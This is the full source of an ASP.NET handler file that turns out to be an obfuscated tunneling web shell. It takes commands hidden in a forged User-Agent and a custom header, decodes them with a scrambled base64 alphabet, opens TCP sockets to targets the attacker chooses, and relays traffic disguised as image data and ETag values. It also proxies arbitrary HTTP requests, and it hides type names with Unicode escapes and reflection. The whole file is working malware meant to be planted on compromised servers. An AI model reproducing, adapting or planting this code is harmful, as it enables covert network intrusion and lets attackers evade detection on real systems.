<%@ WebHandler Language="C#" Class="GenericHandler1" %>

using System;
using System.Web;
using System.IO;
using System.Net;
using System.Net.Sockets;

public class GenericHandler1 : IHttpHandler, System.Web.SessionState.IRequiresSessionState {
    public String StrTr(string input, string frm, string to) {
        String r = "";
		input = input.Replace("data:image/jpg;base64,","");
        for(int i=0; i < input.Length; i++) {
            int index = frm.IndexOf(input[i]);
            if(index != -1)
                r += to[index];
            else
                r += input[i];
        }
        return r;
    }
    
    public void ProcessRequest (HttpContext context) {
        try {
            String en = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            String de = "CE0XgUOIQFsw1tcy+H95alrukYfdznxZR8PJo2qbh4pe6/VDKijTL3v7BAmGMSNW";
            String rUrl = context.Request.Headers.Get("Ijcg");
            if (rUrl != null){
                Uri u = new Uri(System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(StrTr(rUrl, de, en))));
                WebRequest request = WebRequest.Create(u);
                request.Method = context.Request.HttpMethod;
                
                foreach (string key in context.Request.Headers)
                {
                    if (key != "Ijcg"){
                        try{
                            request.Headers.Add(key, context.Request.Headers.Get(key));
                        } catch (Exception e){}
                    }
                }

                int buffLen = context.Request.ContentLength;
                byte[] buff = new byte[buffLen];
                int c = 0;
                if((c = context.Request.InputStream.Read(buff, 0, buff.Length)) > 0) {
                    System.Text.Encoding.Default.GetString(buff);
                    try{
                        Stream body = request.GetRequestStream();
                        body.Write(buff, 0, buff.Length);
                        body.Close();
                    } catch (Exception e){}
                }

                HttpWebResponse response = (HttpWebResponse)request.GetResponse();
                WebHeaderCollection webHeader = response.Headers;
                for (int i=0;i < webHeader.Count; i++)
                {
                    string rkey = webHeader.GetKey(i);
                    if (rkey != "Content-Length" && rkey != "Transfer-Encoding")
                        context.Response.AddHeader(rkey, webHeader[i]);
                }

                StreamReader repBody = new StreamReader(response.GetResponseStream(), System.Text.Encoding.GetEncoding("UTF-8"));
                string rbody = repBody.ReadToEnd();
                context.Response.AddHeader("Content-Length", rbody.Length.ToString());
                context.Response.Write(rbody);
                return;
            }

            context.Response.StatusCode = 200;
            String cmd = null;
            String ua1 = context.Request.Headers.Get("User-Agent");
            if(ua1.IndexOf("apple") > -1)
            {
                String ua11 = ua1.Substring(ua1.IndexOf("6.2;") + 4,(ua1.IndexOf(";Intel") - ua1.IndexOf("6.2;") - 4));
                String ua22 = ua1.Substring(ua1.IndexOf("KHTML,") + 6,(ua1.IndexOf(",like Gecko") - ua1.IndexOf("KHTML,") - 6));
                String mark = ua1.Substring(ua1.IndexOf("7.3 ") + 4,(ua1.IndexOf(" (KHTML,") - ua1.IndexOf("7.3 ") - 4));
                cmd = mark + ua22;
            }

            if (cmd != null) {
                String mark = cmd.Substring(0,8);
                cmd = cmd.Substring(8);
                if (cmd == "ZZJ") {           
					try {
                        String[] ua34 = ua1.Substring(ua1.IndexOf(".6 ") + 3,(ua1.IndexOf(" Safari") - ua1.IndexOf(".6 ") - 3)).Split('/');	
						String ua33 = "";
						String ua44 = "";
						if(ua34.Length !=0)
						{
							ua33 = ua34[0];
							ua44 = ua34[1];
						}
						String target_str = System.Text.Encoding.Default.GetString(Convert.FromBase64String(StrTr(ua44, de, en)));
                        String[] target_ary = target_str.Split('|');
                        String target = target_ary[0];
                        int port = int.Parse(target_ary[1]);
                        IPAddress ip;
                        try {
                            ip = IPAddress.Parse(target);
                        } catch (Exception ex) {
                            IPHostEntry host = Dns.GetHostByName(target);
                            ip = host.AddressList[0];
                        }
						char[] \u0074\u0079\u0070\u0065\u0043\u0068\u0061\u0072\u0073 = new char[] { 'S', 'y', 's', 't', 'e', 'm', '.', 'N', 'e', 't', '.', 'I', 'P', 'E', 'n', 'd', 'P', 'o', 'i', 'n', 't' };
                        string \u0074\u0079\u0070\u0065\u004E\u0061\u006D\u0065 = new string(\u0074\u0079\u0070\u0065\u0043\u0068\u0061\u0072\u0073);
                        Type \u0069\u0070\u0045\u006E\u0064\u0050\u006F\u0069\u006E\u0074\u0054\u0079\u0070\u0065 = Type.GetType(\u0074\u0079\u0070\u0065\u004E\u0061\u006D\u0065);
                        object \u0072\u0065\u006D\u006F\u0074\u0065\u0045\u0050 = Activator.CreateInstance(\u0069\u0070\u0045\u006E\u0064\u0050\u006F\u0069\u006E\u0074\u0054\u0079\u0070\u0065, new object[] { ip, port });
                        Socket sender = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
                        sender.Connect((EndPoint)\u0072\u0065\u006D\u006F\u0074\u0065\u0045\u0050);
                        sender.Blocking = false;
						
						string cacheKey = "socket_" + mark + "_" + Guid.NewGuid().ToString("N");
                        context.Cache.Insert(cacheKey, sender, null, DateTime.Now.AddMinutes(30), System.Web.Caching.Cache.NoSlidingExpiration);
                        context.Cache[mark + "_ref"] = cacheKey;

						String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
						String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
						str = StrTr(str, en, de);
						context.Response.AddHeader("ETeg", "\"" + str + "\"");

                    } catch (Exception ex) {
						String hr = "{\"" + "Jbnic" + "\":\"" + "D7xIS9S09" + "\",\"" + "Hvcja" + "\":\"" + "yMT"  +  "\"}";
						String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
						str = StrTr(str, en, de);
						context.Response.AddHeader("ETeg", "\"" + str + "\"");
                    }
                } else if (cmd == "FI") {
                    try {
                        Socket s = null;
                        string cacheKey = (string)context.Cache[mark + "_ref"];
                        if (cacheKey != null) {
                            s = (Socket)context.Cache[cacheKey];
                        }
                        
                        if (s != null) {
                            s.Close();
                        }
                    } catch (Exception ex) {
                    }
                } else if (cmd == "Xd6Sc5q") {
                    Socket s = null;
                    string cacheKey = (string)context.Cache[mark + "_ref"];
                    if (cacheKey != null) {
                        s = (Socket)context.Cache[cacheKey];
                    }
                    
                    if (s != null) {
                        try {
                            int buffLen = context.Request.ContentLength;
                            byte[] buff = new byte[buffLen];
                            int c = 0;
                            while ((c = context.Request.InputStream.Read(buff, 0, buff.Length)) > 0) {
                                String input = System.Text.Encoding.Default.GetString(buff);
                                string b64 = StrTr(input, de, en);
                                s.Send(Convert.FromBase64String(b64));
                            }
							String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
							String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
							str = StrTr(str, en, de);
							context.Response.AddHeader("ETeg", "\"" + str + "\"");
                        } catch (Exception ex) {
							String hr = "{\"" + "Jbnic" + "\":\"" + "mcS" + "\",\"" + "Hvcja" + "\":\"" + "yMT"  +  "\"}";
							String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
							str = StrTr(str, en, de);
							context.Response.AddHeader("ETeg", "\"" + str + "\"");
                        }
                    }
                } else if (cmd == "UkJLvHgP") {
                    try {
                        Socket s = null;
                        string cacheKey = (string)context.Cache[mark + "_ref"];
                        if (cacheKey != null) {
                            s = (Socket)context.Cache[cacheKey];
                        }
                        
                        if (s != null) {
                            byte[] readBuff = new byte[513];
                            int maxRead = 524288;
                            int readLen = 0;
                            try {
                                int c = s.Receive(readBuff);
                                while (c > 0) {
                                    byte[] newBuff = new byte[c];
                                    Array.Copy(readBuff, 0, newBuff, 0, c);
                                    string b64 = Convert.ToBase64String(newBuff);
                                    string outputStr = "data:image/jpg;base64," + StrTr(b64, en, de);
                                    byte[] outputData = System.Text.Encoding.Default.GetBytes(outputStr);
                                    context.Response.OutputStream.Write(outputData, 0, outputData.Length);
                                    readLen += c;
                                    if (c < 513 || readLen >= maxRead)
                                        break;
                                    c = s.Receive(readBuff);
                                }
                                String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
								String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
								str = StrTr(str, en, de);
								context.Response.AddHeader("ETeg", "\"" + str + "\"");
                            } catch (SocketException ex) {
                                String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
								String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
								str = StrTr(str, en, de);
								context.Response.AddHeader("ETeg", "\"" + str + "\"");
                            }
                        }
                    } catch (Exception ex) {
						String hr = "{\"" + "Hvcja" + "\":\"" + "rPN" + "\"}";
						String str =  Convert.ToBase64String(System.Text.Encoding.Default.GetBytes(hr));
						str = StrTr(str, en, de);
						context.Response.AddHeader("ETeg", "\"" + str + "\"");
                    }
                }
            } else {
                context.Response.Write("<!-- HdgznEy73 -->");
            }
        } catch (Exception ex) {
            context.Response.AddHeader("Hvcja", "yMT");
        }
    }

    public bool IsReusable {
        get {
            return false;
        }
    }
}